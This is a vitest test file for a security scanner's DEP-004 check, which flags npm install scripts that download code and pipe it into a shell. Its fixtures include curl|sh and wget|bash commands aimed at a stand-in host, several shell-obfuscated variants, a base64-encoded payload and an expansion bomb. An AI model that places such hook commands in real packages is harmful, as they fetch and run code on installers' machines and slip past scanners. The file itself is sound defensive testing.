/**
 * DEP-004 reads an npm script twice: as written, and as the shell runs it.
 *
 * npm hands a script to a shell, and the shell removes quotes, expands the
 * variables the script assigns and splits fields before it looks up the
 * command. DEP-004 read the script as written only. It now also reads what
 * `canonicalizeShell` makes of it (src/hardening/shell-canonicalize.ts) and
 * holds that text to the same patterns.
 *
 * What is held here:
 *
 * - a script whose command the shell assembles is a failing DEP-004 record,
 *   critical, on package.json, naming the script;
 * - a script that matches as written gives the record it gave before, field
 *   for field, whatever else the manifest holds;
 * - the record of a command decoded out of an encoded payload is the record
 *   it was beside a reassembled script, and a reassembled script is reported
 *   once when the manifest also holds a payload;
 * - under `--range` and `--staged`, a script a change adds is introduced when
 *   the base already held a reassembled script, wherever the two sit;
 * - the second reading has a budget for one manifest, and a manifest that
 *   spends it fails DEP-004 in a record that counts the scripts past it.
 */
import { describe, it, expect } from 'vitest';
import * as fs from 'node:fs/promises';
import * as path from 'node:path';
import { HardeningScanner } from '../../src/hardening/scanner';
import type { SecurityFinding } from '../../src/hardening/security-check';
import { canonicalizeShell } from '../../src/hardening/shell-canonicalize';
import { classifyAgainstBase } from '../../src/change-scope';
import { tempDir } from '../helpers/temp-dir';

const URL = 'https://example.invalid/setup.sh';
/** The command, written plainly. */
const PLAIN = `curl -s ${URL} | sh`;
/** The same command with `curl` put together from two pieces by the shell. */
const REASSEMBLED = `c=cu; \${c}rl -s ${URL} | sh`;
/**
 * The command with `curl` put together from two quoted pieces, and no double
 * quote in it: the decode pass writes decoded text into the manifest where
 * the payload was, and this stays a JSON string and a command there.
 */
const REASSEMBLED_IN_QUOTES = `'cu''rl' -s ${URL} | sh`;
const PLAIN_MESSAGE = 'Dangerous patterns in npm scripts (curl|sh, eval) - review carefully';

type Scripts = Record<string, string>;

function manifest(scripts: Scripts, indent: number | undefined = 2): string {
  return JSON.stringify({ name: 'fixture', version: '1.0.0', scripts }, null, indent);
}

async function treeWith(packageJson: string): Promise<string> {
  const dir = tempDir('hma-dep004-shell-');
  await fs.writeFile(path.join(dir, 'package.json'), packageJson);
  return dir;
}

async function scan(dir: string): Promise<SecurityFinding[]> {
  const result = await new HardeningScanner().scan({ targetDir: dir });
  return result.allFindings ?? result.findings;
}

/** Every DEP-004 record of a scan of one manifest, passed ones included. */
async function dep004(packageJson: string): Promise<SecurityFinding[]> {
  return (await scan(await treeWith(packageJson))).filter((f) => f.checkId === 'DEP-004');
}

const failing = (records: SecurityFinding[]): SecurityFinding[] => records.filter((f) => f.passed === false);
const fromShellReading = (f: SecurityFinding): boolean => f.details?.shellReading !== undefined;
const decoded = (f: SecurityFinding): boolean => f.details?.decodedPayload !== undefined;

function lineContaining(content: string, needle: string): number {
  const index = content.split('\n').findIndex((l) => l.includes(needle));
  if (index < 0) throw new Error(`fixture has no line containing ${needle}`);
  return index + 1;
}

describe('DEP-004 on an npm script whose command is assembled by the shell', () => {
  it('DEP-004-flags-a-reassembled-curl-in-an-npm-script', async () => {
    // The fixture is what it claims: no `curl` followed by a pipe into a
    // shell as written, and one as the shell runs it.
    expect(REASSEMBLED).not.toMatch(/curl\b.*\|\s*sh/i);
    expect(canonicalizeShell(REASSEMBLED).text).toBe(`c=cu; ${PLAIN}`);

    const records = await dep004(manifest({ build: 'tsc', preinstall: REASSEMBLED, test: 'vitest' }));

    expect(records).toHaveLength(1);
    const [f] = records;
    expect(f.passed).toBe(false);
    expect(f.severity).toBe('critical');
    expect(f.file).toBe('package.json');
    expect(f.name).toBe('Dangerous npm Scripts');
    expect(f.message).toContain('"preinstall"');
    expect(f.message).toContain(PLAIN);
    expect(f.fix).toContain('Remove the curl|sh or wget|sh pattern');
    expect(f.details).toMatchObject({ shellReading: { script: 'preinstall' } });
  });

  it.each([
    ['quotes inside the name', `'cu'"rl" -s ${URL} | sh`],
    ['an escaped letter in the shell that receives it', `curl -s ${URL} | s\\h`],
    ['$IFS between the words', `c=cu; \${c}rl\${IFS}-s\${IFS}${URL}|sh`],
    ['the whole command in one variable', `a=cu; b=rl; cmd="$a$b -s ${URL}"; $cmd | sh`],
    ['wget put together from two variables', `w=wg; e=et; $w$e -qO- ${URL} | bash`],
    ['a substituted download', `c=cu; sh -c "$(\${c}rl -s ${URL})"`],
    ['a string handed to sh -c', `sh -c 'c=cu; \${c}rl -s ${URL} | sh'`],
  ])('reports %s', async (_label, script) => {
    const records = await dep004(manifest({ postinstall: script }));
    expect(failing(records)).toHaveLength(1);
    expect(records).toHaveLength(1);
    expect(records[0].severity).toBe('critical');
    expect(records[0].file).toBe('package.json');
    expect(records[0].details).toMatchObject({ shellReading: { script: 'postinstall' } });
  });

  it('reports each such script by its own name', async () => {
    const records = await dep004(manifest({ preinstall: REASSEMBLED, postinstall: `'cu'"rl" -s ${URL} | sh` }));
    expect(failing(records)).toHaveLength(2);
    expect(records.map((f) => (f.details?.shellReading as { script: string }).script).sort()).toEqual(['postinstall', 'preinstall']);
    expect(new Set(records.map((f) => f.message)).size).toBe(2);
  });

  it('passes a manifest whose scripts hold no such command in either reading', async () => {
    const records = await dep004(manifest({
      build: 'tsc -p . && node scripts/copy.mjs',
      lint: 'out=dist; eslint "src/**/*.ts" --output-file "$out/lint.txt"',
      fetch: `c=cu; \${c}rl -s ${URL} -o setup.sh`,
      test: 'CI=1 vitest run',
    }));
    expect(records).toHaveLength(1);
    expect(records[0].passed).toBe(true);
    expect(records[0].message).toBe('npm scripts appear safe');
    expect(records[0].file).toBeUndefined();
  });
});

describe('DEP-004 on a script that matches as written gives the record it gave before', () => {
  /** The one record of the text as written, which a harmless script in the other's place must leave equal. */
  async function plainRecord(scripts: Scripts): Promise<SecurityFinding> {
    const records = failing(await dep004(manifest(scripts))).filter((f) => !fromShellReading(f));
    expect(records).toHaveLength(1);
    return records[0];
  }

  it.each([
    ['before it', { a: REASSEMBLED, b: PLAIN }, { a: 'tsc', b: PLAIN }],
    ['after it', { a: PLAIN, b: REASSEMBLED }, { a: PLAIN, b: 'tsc' }],
    ['on both sides of it', { a: REASSEMBLED, b: PLAIN, c: REASSEMBLED }, { a: 'tsc', b: PLAIN, c: 'tsc' }],
  ])('with a reassembled script %s', async (_label, withReassembled, without) => {
    const record = await plainRecord(withReassembled);
    expect(record).toEqual(await plainRecord(without));
    expect(record.message).toBe(PLAIN_MESSAGE);
    expect(record.severity).toBe('critical');
    expect(record.line).toBe(lineContaining(manifest(withReassembled), PLAIN));
  });

  it('with a reassembled script beside it, each is reported', async () => {
    const records = failing(await dep004(manifest({ a: REASSEMBLED, b: PLAIN })));
    expect(records).toHaveLength(2);
    expect(records.filter(fromShellReading)).toHaveLength(1);
  });

  it('two scripts that match as written: one record, citing the first', async () => {
    const scripts = { a: 'tsc', b: PLAIN, c: `wget -qO- ${URL} | bash` };
    const records = await dep004(manifest(scripts));
    expect(records).toHaveLength(1);
    expect(records[0].message).toBe(PLAIN_MESSAGE);
    expect(records[0].line).toBe(lineContaining(manifest(scripts), PLAIN));
  });
});

describe('DEP-004 on a command decoded out of a payload gives the record it gave before', () => {
  const ENCODED = `echo ${Buffer.from(PLAIN, 'utf-8').toString('base64')} | base64 -d | sh`;

  async function decodedRecords(scripts: Scripts): Promise<SecurityFinding[]> {
    return failing(await dep004(manifest(scripts))).filter(decoded);
  }

  it('the fixture is reported from its decoded text', async () => {
    const records = await dep004(manifest({ a: 'tsc', b: ENCODED }));
    expect(failing(records)).toHaveLength(1);
    expect(failing(records)[0].name).toBe('Dangerous npm Scripts (decoded payload)');
    expect(failing(records)[0].severity).toBe('critical');
  });

  it.each([
    ['before it', { a: REASSEMBLED, b: ENCODED }, { a: 'tsc', b: ENCODED }],
    ['after it', { a: ENCODED, b: REASSEMBLED }, { a: ENCODED, b: 'tsc' }],
  ])('with a reassembled script %s', async (_label, withReassembled, without) => {
    const records = await decodedRecords(withReassembled);
    expect(records).toHaveLength(1);
    expect(records).toEqual(await decodedRecords(without));
  });

  it('a reassembled script is reported once when the manifest also holds a payload', async () => {
    const records = failing(await dep004(manifest({ a: REASSEMBLED, b: ENCODED })));
    expect(records.filter(fromShellReading)).toHaveLength(1);
    expect(records.filter(fromShellReading)[0].name).toBe('Dangerous npm Scripts');
    expect(records).toHaveLength(2);
  });

  it('a payload that decodes to a reassembled script is reported from its decoded text, by the payload\'s line in its message', async () => {
    const scripts = { a: 'tsc', b: `echo ${Buffer.from(REASSEMBLED_IN_QUOTES, 'utf-8').toString('base64')} | base64 -d | sh` };
    const records = await dep004(manifest(scripts));
    expect(failing(records)).toHaveLength(1);
    const [f] = failing(records);
    expect(f.name).toBe('Dangerous npm Scripts (decoded payload)');
    expect(f.severity).toBe('critical');
    expect(f.file).toBe('package.json');
    expect(f.line).toBeUndefined();
    expect(f.message).toContain(`package.json:${lineContaining(manifest(scripts), 'base64 -d')}: a base64 payload decodes to`);
    expect(fromShellReading(f)).toBe(true);
  });

  it('a reassembled script is reported once beside a payload no rule matches', async () => {
    const harmless = `echo ${Buffer.from('echo the build is done, nothing else to do here', 'utf-8').toString('base64')} | base64 -d`;
    const records = failing(await dep004(manifest({ a: REASSEMBLED, b: harmless })));
    expect(records).toHaveLength(1);
    expect(records[0].name).toBe('Dangerous npm Scripts');
  });
});

describe('DEP-004 under --range and --staged: a script a change adds is introduced', () => {
  /** Scan both manifests and classify the head's DEP-004 records against the base's, as `--range` does. */
  async function introducedBy(base: string, head: string): Promise<SecurityFinding[]> {
    const baseDir = await treeWith(base);
    const headDir = await treeWith(head);
    const only = (all: SecurityFinding[]) => all.filter((f) => f.checkId === 'DEP-004');
    const { kept } = classifyAgainstBase(
      only(await scan(headDir)),
      only(await scan(baseDir)),
      { prefix: '', renames: new Map() },
      { headDir, baseDir },
    );
    return kept.filter((f) => f.passed === false);
  }

  it.each([
    ['after the reassembled script the base held', { a: REASSEMBLED }, { a: REASSEMBLED, b: PLAIN }, 2],
    ['before the reassembled script the base held', { b: REASSEMBLED }, { a: PLAIN, b: REASSEMBLED }, 2],
    ['to a manifest written on one line', { a: REASSEMBLED }, { a: REASSEMBLED, b: PLAIN }, undefined],
  ] as const)('a script that matches as written, added %s', async (_label, base, head, indent) => {
    const introduced = await introducedBy(manifest(base, indent), manifest(head, indent));
    expect(introduced).toHaveLength(1);
    expect(introduced[0].message).toBe(PLAIN_MESSAGE);
    expect(introduced[0].severity).toBe('critical');
  });

  it('a script that matches as written, brought into force on the line the reassembled script is on', async () => {
    // The line that holds both scripts is the same on the two sides. At the
    // base a later `b` replaces the one on it; the change removes that later
    // entry and gives `a` a later value instead.
    const shared = `    "a": ${JSON.stringify(REASSEMBLED)}, "b": ${JSON.stringify(PLAIN)},`;
    const base = ['{', '  "scripts": {', shared, '    "b": "tsc"', '  }', '}'].join('\n');
    const head = ['{', '  "scripts": {', shared, '    "a": "tsc"', '  }', '}'].join('\n');
    expect(JSON.parse(base).scripts).toEqual({ a: REASSEMBLED, b: 'tsc' });
    expect(JSON.parse(head).scripts).toEqual({ a: 'tsc', b: PLAIN });

    const introduced = await introducedBy(base, head);
    expect(introduced).toHaveLength(1);
    expect(introduced[0].message).toBe(PLAIN_MESSAGE);
  });

  it('a script that matches as written, brought into force on the line of a payload that decodes to a reassembled script', async () => {
    const encoded = `echo ${Buffer.from(REASSEMBLED_IN_QUOTES, 'utf-8').toString('base64')} | base64 -d | sh`;
    const shared = `    "a": ${JSON.stringify(encoded)}, "b": ${JSON.stringify(PLAIN)},`;
    const base = ['{', '  "scripts": {', shared, '    "b": "tsc"', '  }', '}'].join('\n');
    const head = ['{', '  "scripts": {', shared, '    "a": "tsc"', '  }', '}'].join('\n');
    expect(JSON.parse(base).scripts).toEqual({ a: encoded, b: 'tsc' });
    expect(JSON.parse(head).scripts).toEqual({ a: 'tsc', b: PLAIN });
    // The base holds a record of its own, made from the payload on that line.
    const atBase = (await dep004(base)).filter((f) => f.passed === false);
    expect(atBase).toHaveLength(1);
    expect(atBase[0].details).toMatchObject({ shellReading: { script: 'a' }, decodedPayload: { line: 3 } });

    const introduced = await introducedBy(base, head);
    expect(introduced).toHaveLength(1);
    expect(introduced[0].message).toBe(PLAIN_MESSAGE);
  });

  it('a payload that decodes to the command, added beside the reassembled script the base held', async () => {
    const encoded = `echo ${Buffer.from(PLAIN, 'utf-8').toString('base64')} | base64 -d | sh`;
    const introduced = await introducedBy(manifest({ a: REASSEMBLED }), manifest({ a: REASSEMBLED, b: encoded }));
    expect(introduced).toHaveLength(1);
    expect(introduced[0].name).toBe('Dangerous npm Scripts (decoded payload)');
  });

  it('a reassembled script the base held is not introduced again', async () => {
    const introduced = await introducedBy(manifest({ a: REASSEMBLED }), manifest({ a: REASSEMBLED, b: 'tsc' }));
    expect(introduced).toEqual([]);
  });

  it.each([
    ['to a manifest that held none', { a: 'tsc' }, { a: 'tsc', b: REASSEMBLED }],
    ['after another the base held', { a: REASSEMBLED }, { a: REASSEMBLED, b: `'cu'"rl" -s ${URL} | sh` }],
    ['before another the base held', { b: REASSEMBLED }, { a: `'cu'"rl" -s ${URL} | sh`, b: REASSEMBLED }],
  ])('a reassembled script a change adds %s is introduced', async (_label, base, head) => {
    const introduced = await introducedBy(manifest(base), manifest(head));
    expect(introduced).toHaveLength(1);
    expect(introduced[0].details).toMatchObject({ shellReading: { script: 'b' in base && !('a' in base) ? 'a' : 'b' } });
  });
});

describe('DEP-004 bounds the second reading of one manifest and fails a manifest that reaches the bound', () => {
  /** A script of about 130 characters that the shell expands to more than a megabyte. */
  const EXPANDING = `a=aaaaaaaaaaaaaaaa;${'a=$a$a;'.repeat(16)}:`;

  it('the fixture expands past a megabyte and matches no pattern', async () => {
    expect(EXPANDING.length).toBeLessThan(200);
    expect(canonicalizeShell(EXPANDING).text.length).toBeGreaterThan(1 << 20);
    const records = await dep004(manifest({ a: EXPANDING }));
    expect(records).toHaveLength(1);
    expect(records[0].passed).toBe(true);
  });

  it('scripts before the bound are read as the shell runs them', async () => {
    const records = await dep004(manifest({ a: EXPANDING, b: EXPANDING, c: EXPANDING, d: REASSEMBLED }));
    expect(records).toHaveLength(1);
    expect(records[0].passed).toBe(false);
    expect(records[0].details).toMatchObject({ shellReading: { script: 'd' } });
  });

  it('a manifest that reaches the bound fails DEP-004 with a record that counts the scripts past it', async () => {
    const records = await dep004(manifest({ a: EXPANDING, b: EXPANDING, c: EXPANDING, d: EXPANDING, e: 'tsc', f: 'vitest' }));
    expect(records).toHaveLength(1);
    expect(records[0].passed).toBe(false);
    expect(records[0].severity).toBe('critical');
    expect(records[0].file).toBe('package.json');
    expect(records[0].message).toContain(`more than ${4 * (1 << 20)} characters`);
    expect(records[0].message).toContain('2 script(s) were read as written only');
    expect(records[0].details).toMatchObject({ shellReading: { scriptsReadAsWrittenOnly: 2 } });
  });

  it('a reassembled script past the bound: the manifest fails DEP-004 all the same', async () => {
    const records = await dep004(manifest({ a: EXPANDING, b: EXPANDING, c: EXPANDING, d: EXPANDING, e: REASSEMBLED }));
    expect(records).toHaveLength(1);
    expect(records[0].passed).toBe(false);
    expect(records[0].severity).toBe('critical');
    expect(records[0].details).toMatchObject({ shellReading: { scriptsReadAsWrittenOnly: 1 } });
  });

  it('a script past the bound that matches as written gives the record it gave before', async () => {
    const past = await dep004(manifest({ a: EXPANDING, b: EXPANDING, c: EXPANDING, d: EXPANDING, e: EXPANDING, f: PLAIN }));
    const plain = await dep004(manifest({ a: 'tsc', b: 'tsc', c: 'tsc', d: 'tsc', e: 'tsc', f: PLAIN }));
    expect(plain).toHaveLength(1);
    expect(plain[0].message).toBe(PLAIN_MESSAGE);
    expect(past.filter((f) => !fromShellReading(f))).toEqual(plain);
    expect(past.filter(fromShellReading)).toHaveLength(1);
  });
});
